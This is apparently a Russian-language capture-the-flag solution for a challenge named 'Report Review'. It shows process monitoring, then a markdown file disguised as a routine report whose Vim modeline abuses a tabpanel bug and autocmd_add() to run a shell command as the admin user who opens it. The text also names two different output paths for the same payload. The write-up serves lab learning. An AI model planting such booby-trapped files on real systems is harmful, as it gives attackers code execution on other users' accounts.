# Report Review solve

1. Подключаемся как `player` и читаем подсказку в `~/README.txt`.

2. Директория `/opt/reports/incoming` доступна на запись, но не листается. Поэтому удобнее следить за процессами:

```sh
watch -n 0.2 'ps -efww | egrep "sshd: admin|find /opt/reports/incoming|vim .*reports/incoming"'
```

3. Через некоторое время видно, что отдельная админская машина логинится по SSH как `admin`, делает `find` по директории с отчетами, а потом открывает их прямо на этом хосте в Vim:

```sh
find /opt/reports/incoming -maxdepth 1 -type f -name '*.md' -printf '%T@ %p\n'
vim -u NONE -U NONE -N -i NONE -n -- /opt/reports/incoming/daily-backlog.md /opt/reports/incoming/latency-summary.md /opt/reports/incoming/weekend-incidents.md
```

Значит, админ реально открывает markdown-файлы из `/opt/reports/incoming` в уязвимом Vim от имени `admin`. Поэтому достаточно положить туда свой отчет и дождаться следующего обхода.

4. Создаем вредоносный markdown с modeline. Она использует баг с `tabpanel` и регистрирует `SafeStateAgain`-autocmd через `autocmd_add()`. Важно: payload живет внутри `:set ...`, поэтому в команде лучше избегать пробелов. Ниже вариант без пробелов, который читает `/flag.txt` от имени `admin` и пишет результат в `/tmp/review-flag`:

```sh
cat > /opt/reports/incoming/zzz-q2-followup.md <<'EOF'
# Q2 Follow-up

Pending reviewer note. Please reopen after dashboards settle.

<!-- vim: set showtabpanel=2 tabpanel=%{%autocmd_add([{'event'\:'SafeStateAgain','pattern'\:'*','cmd'\:'!cat</flag.txt>/tmp/flag','once'\:1}])%}: -->
EOF
```

5. Ждем следующего входа `admin` и читаем флаг:

```sh
cat /tmp/flag
```

Результат:

```text
goctf{flag}
```
